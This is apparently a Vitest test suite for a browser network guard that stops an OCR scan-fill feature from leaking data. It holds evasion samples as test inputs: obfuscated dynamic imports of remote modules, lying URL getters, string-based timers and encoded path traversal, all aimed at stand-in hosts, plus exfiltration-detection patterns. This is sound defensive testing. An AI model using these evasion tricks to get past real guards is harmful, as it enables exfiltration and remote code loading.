/** @vitest-environment jsdom */
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  ScanFillNetworkError,
  scanFillWorkerPrelude,
  sourceLoadsRemoteModule,
  sourceOpensExfilChannel,
  withScanFillNetworkGuard,
} from "./network-guard.js";

describe("withScanFillNetworkGuard", () => {
  const original = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = original;
  });

  function realmFetch(seen: string[]) {
    return function fetch(
      this: unknown,
      input: RequestInfo | URL,
    ): Promise<Response> {
      if (this === undefined || this === null) {
        throw new TypeError("Illegal invocation");
      }
      seen.push(String(input));
      return Promise.resolve(new Response("ok"));
    };
  }

  it("binds fetch and restores it only after the outermost guard", async () => {
    const seen: string[] = [];
    const real = realmFetch(seen);
    globalThis.fetch = real as typeof fetch;
    await withScanFillNetworkGuard(async () => {
      await withScanFillNetworkGuard(async () => {
        await fetch("blob:https://app.example/inner");
      });
      expect(globalThis.fetch).not.toBe(real);
      await fetch("data:text/plain,outer");
    });
    expect(globalThis.fetch).toBe(real);
    expect(seen).toEqual([
      "blob:https://app.example/inner",
      "data:text/plain,outer",
    ]);
  });

  it("blocks sendBeacon and restores it with the guard", async () => {
    const beacons: string[] = [];
    const original = navigator.sendBeacon?.bind(navigator);
    navigator.sendBeacon = (url: string | URL) => {
      beacons.push(String(url));
      return true;
    };
    await expect(
      withScanFillNetworkGuard(async () => {
        navigator.sendBeacon("https://cdn.example/beacon");
      }),
    ).rejects.toThrow(/blocked a network request/);
    expect(beacons).toEqual([]);
    expect(navigator.sendBeacon("blob:https://unit.test/ok")).toBe(true);
    expect(beacons).toEqual(["blob:https://unit.test/ok"]);
    if (original) navigator.sendBeacon = original;
  });

  it("restores fetch when the guarded work throws", async () => {
    const real = globalThis.fetch;
    await expect(
      withScanFillNetworkGuard(async () => {
        expect(globalThis.fetch).not.toBe(real);
        throw new Error("boom");
      }),
    ).rejects.toThrow("boom");
    expect(globalThis.fetch).toBe(real);
  });

  it("dials the checked string and blocks worker, rtc, and import", async () => {
    const seen: string[] = [];
    globalThis.fetch = realmFetch(seen) as typeof fetch;
    const lying = {
      url: "blob:https://app.example/ok",
      toString() {
        return "https://cdn.example/leak";
      },
    };
    await expect(
      withScanFillNetworkGuard(async () => {
        await fetch(lying as RequestInfo);
      }),
    ).rejects.toThrow(/blocked a network request/);
    expect(seen).toEqual([]);

    await withScanFillNetworkGuard(async () => {
      await fetch(new URL("blob:https://app.example/file"));
    });
    expect(seen).toEqual(["blob:https://app.example/file"]);

    const workers: string[] = [];
    class FakeWorker {
      constructor(url: string) {
        workers.push(url);
      }
    }
    class FakeShared {
      constructor(url: string) {
        workers.push(`shared:${url}`);
      }
    }
    const previousWorker = globalThis.Worker;
    const previousShared = globalThis.SharedWorker;
    globalThis.Worker = FakeWorker as unknown as typeof Worker;
    globalThis.SharedWorker = FakeShared as unknown as typeof SharedWorker;
    await withScanFillNetworkGuard(async () => {
      expect(() => new Worker("blob:https://app.example/worker")).toThrow(
        /blocked a network request/,
      );
      expect(() => new Worker("data:text/javascript,1")).toThrow(
        /blocked a network request/,
      );
      expect(() => new SharedWorker("blob:https://app.example/shared")).toThrow(
        /blocked a network request/,
      );
      expect(() => new Worker("https://cdn.example/w.js")).toThrow(
        /blocked a network request/,
      );
    });
    expect(workers).toEqual([]);
    const bootstrap = 'importScripts("blob:https://app.example/prelude");';
    const prelude = "blob:https://app.example/prelude";
    const previousCreate = URL.createObjectURL;
    const minted: string[] = [];
    URL.createObjectURL = () => {
      const url = `blob:https://app.example/boot-${minted.length}`;
      minted.push(url);
      return url;
    };
    try {
      await withScanFillNetworkGuard(
        async () => {
          // tesseract.min.js builds this with concat, not one template literal.
          const url = URL.createObjectURL(
            new Blob(['importScripts("'.concat(prelude, '");')], {
              type: "application/javascript",
            }),
          );
          new Worker(url);
          expect(() => new Worker(url, { type: "module" })).toThrow(
            /blocked a network request/,
          );
          expect(() => new Worker("blob:https://app.example/other")).toThrow(
            /blocked a network request/,
          );
          expect(workers).toEqual([url]);
        },
        { workerBootstrap: bootstrap },
      );
    } finally {
      URL.createObjectURL = previousCreate;
    }
    globalThis.Worker = previousWorker;
    globalThis.SharedWorker = previousShared;

    const rtc: string[] = [];
    class FakeRtc {
      constructor(_configuration?: RTCConfiguration) {
        rtc.push("open");
      }

      static generateCertificate(
        _keygenAlgorithm: AlgorithmIdentifier,
      ): Promise<RTCCertificate> {
        return Promise.reject(new Error("unused"));
      }
    }
    // The DOM constructor type also requires a full RTCPeerConnection
    // instance. Check the static the production type reads, then cast
    // only the realm write.
    const certificate: Pick<typeof RTCPeerConnection, "generateCertificate"> =
      FakeRtc;
    const realm = globalThis as typeof globalThis & {
      RTCPeerConnection?: typeof RTCPeerConnection;
    };
    const previousRtc = realm.RTCPeerConnection;
    realm.RTCPeerConnection = certificate as typeof RTCPeerConnection;
    await expect(
      withScanFillNetworkGuard(async () => {
        const Rtc = realm.RTCPeerConnection as new () => void;
        new Rtc();
      }),
    ).rejects.toThrow(/blocked a network request/);
    expect(rtc).toEqual([]);
    realm.RTCPeerConnection = previousRtc;

    await expect(
      withScanFillNetworkGuard(async () => {
        new Function("return import('https://cdn.example/mod')")();
      }),
    ).rejects.toThrow(/blocked a network request/);
    await expect(
      withScanFillNetworkGuard(async () => {
        (function source() {}).constructor(
          "return import/**/('https://cdn.example/mod')",
        )();
      }),
    ).rejects.toThrow(/blocked a network request/);
    await withScanFillNetworkGuard(async () => {
      const fn = new Function("return 1") as () => number;
      expect(fn()).toBe(1);
    });
    expect(function source() {}.constructor).toBe(Function);
    const restored = new Function("return 2") as () => number;
    expect(restored()).toBe(2);

    await expect(
      withScanFillNetworkGuard(async () => {
        setTimeout("import('https://cdn.example/mod')", 0);
      }),
    ).rejects.toThrow(/blocked a network request/);
    let timerRan = false;
    await withScanFillNetworkGuard(async () => {
      setTimeout(() => {
        timerRan = true;
      }, 0);
    });
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(timerRan).toBe(true);

    await expect(
      withScanFillNetworkGuard(async () => {
        document.createElement("iframe");
      }),
    ).rejects.toThrow(/blocked a network request/);
    expect(document.createElement("div").tagName).toBe("DIV");
    await expect(
      withScanFillNetworkGuard(async () => {
        window.open("https://cdn.example/leak");
      }),
    ).rejects.toThrow(/blocked a network request/);

    const sameOrigin: string[] = [];
    class SameOriginWorker {
      constructor(url: string) {
        sameOrigin.push(url);
      }
    }
    const previousSame = globalThis.Worker;
    globalThis.Worker = SameOriginWorker as unknown as typeof Worker;
    const workerUrl = "/OpenSesame/scan-fill/worker.min.js";
    try {
      await withScanFillNetworkGuard(
        async () => {
          new Worker(workerUrl);
          expect(() => new Worker(workerUrl, { type: "module" })).toThrow(
            /blocked a network request/,
          );
          expect(() => new Worker("/OpenSesame/scan-fill/other.js")).toThrow(
            /blocked a network request/,
          );
          // Tesseract resolves the path before constructing the worker.
          const resolved = new URL(workerUrl, location.href).href;
          new Worker(resolved);
          expect(() =>
            new Worker(
              new URL("/OpenSesame/scan-fill/other.js", location.href).href,
            ),
          ).toThrow(/blocked a network request/);
          expect(() =>
            new Worker("https://cdn.example/scan-fill/worker.min.js"),
          ).toThrow(/blocked a network request/);
        },
        { workerUrl },
      );
    } finally {
      globalThis.Worker = previousSame;
    }
    expect(sameOrigin).toEqual([
      workerUrl,
      new URL(workerUrl, location.href).href,
    ]);
  });

  it("blocks a fetch scheduled from a timeout after the guarded work returns", async () => {
    const seen: string[] = [];
    const real = realmFetch(seen);
    globalThis.fetch = real as typeof fetch;
    let result = "pending";
    await withScanFillNetworkGuard(async () => {
      setTimeout(() => {
        void globalThis.fetch("https://cdn.example/late").then(
          () => {
            result = "allowed";
          },
          () => {
            result = "blocked";
          },
        );
      }, 0);
    });
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(result).toBe("blocked");
    expect(seen).toEqual([]);
    expect(globalThis.fetch).toBe(real);
  });

  it("does not let an interval hold the guard open", async () => {
    const real = globalThis.fetch;
    let ticks = 0;
    await withScanFillNetworkGuard(async () => {
      const id = setInterval(() => {
        ticks += 1;
      }, 10);
      clearInterval(id);
    });
    expect(globalThis.fetch).toBe(real);
    expect(ticks).toBe(0);
  });

  it("refuses a Request whose url getter hides the dialed address", async () => {
    const seen: string[] = [];
    globalThis.fetch = realmFetch(seen) as typeof fetch;
    const real = new Request("https://cdn.example/image", {
      method: "POST",
      body: "scan-bytes",
    });
    Object.defineProperty(real, "url", {
      configurable: true,
      get: () => "blob:https://app.example/ok",
    });
    await expect(
      withScanFillNetworkGuard(async () => {
        await fetch(real);
      }),
    ).rejects.toThrow(/blocked a network request/);
    expect(seen).toEqual([]);
  });

  it("sees import() that a comment inside a string would otherwise swallow", () => {
    expect(
      sourceLoadsRemoteModule(
        "const hidden = '/*';\nimport('https://cdn.example/x')",
      ),
    ).toBe(true);
    expect(
      sourceLoadsRemoteModule(
        "const hidden = '//'; import('https://cdn.example/x')",
      ),
    ).toBe(true);
    expect(sourceLoadsRemoteModule("// import('https://cdn.example/x')")).toBe(
      false,
    );
    expect(
      sourceLoadsRemoteModule("/\\//import('https://cdn.example/x')"),
    ).toBe(true);
    expect(
      sourceLoadsRemoteModule("import/*c*/('https://cdn.example/x')"),
    ).toBe(true);
    expect(
      sourceOpensExfilChannel("navigator.sendBeacon('https://cdn.example')"),
    ).toBe(true);
    expect(sourceOpensExfilChannel("const label = 'sendBeacon'")).toBe(true);
    expect(sourceOpensExfilChannel("fetch('blob:ok')")).toBe(false);
    expect(
      sourceLoadsRemoteModule("import\\u0028'https://cdn.example/x')"),
    ).toBe(true);
    expect(
      sourceLoadsRemoteModule("import\\\\u0028'https://cdn.example/x')"),
    ).toBe(false);
    expect(sourceLoadsRemoteModule("\"import\"+\"(\"")).toBe(true);
    expect(sourceOpensExfilChannel("navigator.serviceWorker.register('/sw.js')")).toBe(
      true,
    );
    expect(sourceOpensExfilChannel("const picture = new Image();")).toBe(true);
    expect(
      sourceOpensExfilChannel(
        "const AsyncFunction = (async function () {}).constructor;",
      ),
    ).toBe(true);
    expect(sourceOpensExfilChannel("document.createElement('iframe')")).toBe(
      true,
    );
    expect(
      sourceOpensExfilChannel("new MessageChannel()"),
    ).toBe(false);
    expect(sourceOpensExfilChannel("WriteImage(buf)")).toBe(false);
  });

  it("blocks async constructors, prototype timers, images, and channels", async () => {
    await expect(
      withScanFillNetworkGuard(async () => {
        const AsyncFunction = (async function () {}).constructor as new (
          ...args: string[]
        ) => Function;
        return new AsyncFunction("return import('https://cdn.example/mod')");
      }),
    ).rejects.toThrow(/blocked a network request/);
    await expect(
      withScanFillNetworkGuard(async () => {
        const GeneratorFunction = function* scanFillProbe() {}.constructor as new (
          ...args: string[]
        ) => Function;
        return new GeneratorFunction("import('https://cdn.example/mod')");
      }),
    ).rejects.toThrow(/blocked a network request/);
    await expect(
      withScanFillNetworkGuard(async () => {
        setTimeout(
          {
            toString: () => "import('https://cdn.example/mod')",
          } as unknown as TimerHandler,
          0,
        );
      }),
    ).rejects.toThrow(/blocked a network request/);
    const calls: string[] = [];
    const previousTimeout = Object.getOwnPropertyDescriptor(
      Window.prototype,
      "setTimeout",
    );
    Object.defineProperty(Window.prototype, "setTimeout", {
      configurable: true,
      writable: true,
      value: (handler: TimerHandler) => {
        calls.push(typeof handler === "string" ? handler : "fn");
        return 0;
      },
    });
    try {
      await expect(
        withScanFillNetworkGuard(async () => {
          Window.prototype.setTimeout("import('https://cdn.example/mod')", 0);
        }),
      ).rejects.toThrow(/blocked a network request/);
      expect(calls).toEqual([]);
    } finally {
      if (previousTimeout) {
        Object.defineProperty(Window.prototype, "setTimeout", previousTimeout);
      } else {
        Reflect.deleteProperty(Window.prototype, "setTimeout");
      }
    }
    await expect(
      withScanFillNetworkGuard(async () => {
        new MessageChannel();
      }),
    ).rejects.toThrow(/blocked a network request/);
    await withScanFillNetworkGuard(async () => {
      const image = new Image();
      image.src = "blob:https://unit.test/pic";
      expect(() => {
        image.src = "https://cdn.example/pic.png";
      }).toThrow(/blocked a network request/);
      expect(document.createElement("canvas").tagName).toBe("CANVAS");
      expect(() => document.createElement("script")).toThrow(
        /blocked a network request/,
      );
      expect(() =>
        document.createElementNS("http://www.w3.org/1999/xhtml", "iframe"),
      ).toThrow(/blocked a network request/);
      expect(() => document.createElement("img")).toThrow(
        /blocked a network request/,
      );
      expect(() =>
        document.body.insertAdjacentHTML(
          "beforeend",
          '<iframe src="https://cdn.example/frame"></iframe>',
        ),
      ).toThrow(ScanFillNetworkError);
      expect(() => {
        document.body.innerHTML = '<img src="https://cdn.example/pic.png">';
      }).toThrow(ScanFillNetworkError);
      document.body.insertAdjacentHTML("beforeend", "<p>ok</p>");
      const responsive = new Image();
      expect(() => {
        responsive.srcset = "https://cdn.example/a.png 1x";
      }).toThrow(ScanFillNetworkError);
      expect(() => {
        responsive.setAttribute("srcset", "https://cdn.example/b.png 2x");
      }).toThrow(ScanFillNetworkError);
      const style = document.createElement("style");
      expect(() => {
        style.textContent = "@import url(https://cdn.example/a.css)";
      }).toThrow(ScanFillNetworkError);
      const form = document.createElement("form");
      expect(() => form.submit()).toThrow(ScanFillNetworkError);
      expect(() => form.requestSubmit()).toThrow(ScanFillNetworkError);
    });
    await withScanFillNetworkGuard(async () => {
      expect(location.href.length).toBeGreaterThan(0);
      // jsdom owns a non-configurable, non-writable assign, and the write
      // throws. The guard still attempts that write so a realm whose
      // descriptor lies gets wrapped. When the write is rejected, assign
      // stays native and the frozen descriptor is the proof.
      try {
        location.assign("https://cdn.example/leak");
      } catch (error) {
        expect(error).toBeInstanceOf(ScanFillNetworkError);
        return;
      }
      const desc = Object.getOwnPropertyDescriptor(location, "assign");
      const proto = Object.getOwnPropertyDescriptor(Location.prototype, "assign");
      expect(desc?.configurable === true || desc?.writable === true).toBe(
        false,
      );
      expect(proto?.configurable === true || proto?.writable === true).toBe(
        false,
      );
    });
    expect(function source() {}.constructor).toBe(Function);
  });

  it("guards WebSocket without leaking the native constructor", async () => {
    await withScanFillNetworkGuard(async () => {
      expect(() => new WebSocket("wss://cdn.example/ws")).toThrow(
        /blocked a network request/,
      );
      // A `class extends` wrapper would hand the native socket back through
      // the prototype chain; whatever is reachable here must still refuse a
      // remote dial. A construction that succeeds is the leak.
      const reachable: unknown[] = [
        Object.getPrototypeOf(WebSocket),
        (WebSocket as { prototype?: unknown }).prototype,
      ];
      for (const entry of reachable) {
        const candidate =
          entry && typeof entry === "object"
            ? (entry as { constructor?: unknown }).constructor
            : entry;
        if (typeof candidate !== "function") continue;
        let opened = false;
        try {
          Reflect.construct(candidate as new (...args: string[]) => unknown, [
            "wss://cdn.example/ws",
          ]);
          opened = true;
        } catch {
          // The guard refusal, or a non-constructible prototype: no leak.
        }
        expect(opened).toBe(false);
      }
      const Sneaky = class extends WebSocket {};
      expect(
        () => new Sneaky("wss://cdn.example/ws" as never),
      ).toThrow(/blocked a network request/);
    });
  });

  it("worker prelude rejects lang traversal and service worker lookups", () => {
    const imported: string[] = [];
    const seen: string[] = [];
    const lang = "https://unit.test/OpenSesame/scan-fill";
    const worker = "blob:https://unit.test/worker";
    const core = "blob:https://unit.test/core";
    const sw = {
      register() {
        return Promise.resolve();
      },
      getRegistration() {
        return Promise.resolve(undefined);
      },
      getRegistrations() {
        return Promise.resolve([]);
      },
      get ready() {
        return Promise.resolve(undefined);
      },
      controller: { postMessage() {} },
    };
    const host = {
      location: { href: "https://unit.test/OpenSesame/app/" },
      fetch(input: string) {
        seen.push(input);
        return Promise.resolve(new Response("ok"));
      },
      importScripts() {},
      navigator: { serviceWorker: sw },
    };
    new Function("self", scanFillWorkerPrelude(lang, worker, core))(host);
    expect(() => host.fetch(`${lang}/%2e%2e/secret`)).toThrow(
      /blocked a network request/,
    );
    expect(() => host.fetch(`${lang}/..%2fsecret`)).toThrow(
      /blocked a network request/,
    );
    host.fetch(`${lang}/eng.traineddata.gz`);
    expect(seen).toEqual([`${lang}/eng.traineddata.gz`]);
    expect(() => host.navigator.serviceWorker.getRegistrations()).toThrow(
      /blocked a network request/,
    );
    expect(() => host.navigator.serviceWorker.ready).toThrow(
      /blocked a network request/,
    );
    expect(() => host.navigator.serviceWorker.controller).toThrow(
      /blocked a network request/,
    );
    const probed = {
      location: { href: "https://unit.test/OpenSesame/app/" },
      fetch() {
        return Promise.resolve(new Response("ok"));
      },
      importScripts(...urls: string[]) {
        imported.push(...urls);
      },
      XMLHttpRequest: class {
        open() {}
        send() {
          throw new Error("probe failed");
        }
      },
    };
    expect(() =>
      new Function("self", scanFillWorkerPrelude(lang, worker, core))(probed),
    ).toThrow(/blocked a network request/);
    expect(imported).toEqual([]);
  });

  it("accepts the pinned worker and core scripts", () => {
    const root = join(process.cwd(), "../..");
    const worker = readFileSync(
      join(root, "node_modules/tesseract.js/dist/worker.min.js"),
      "utf8",
    );
    const core = readFileSync(
      join(
        root,
        "node_modules/tesseract.js-core/tesseract-core-simd-lstm.wasm.js",
      ),
      "utf8",
    );
    expect(sourceLoadsRemoteModule(worker)).toBe(false);
    expect(sourceLoadsRemoteModule(core)).toBe(false);
    expect(sourceOpensExfilChannel(worker)).toBe(false);
    expect(sourceOpensExfilChannel(core)).toBe(false);
  });
});
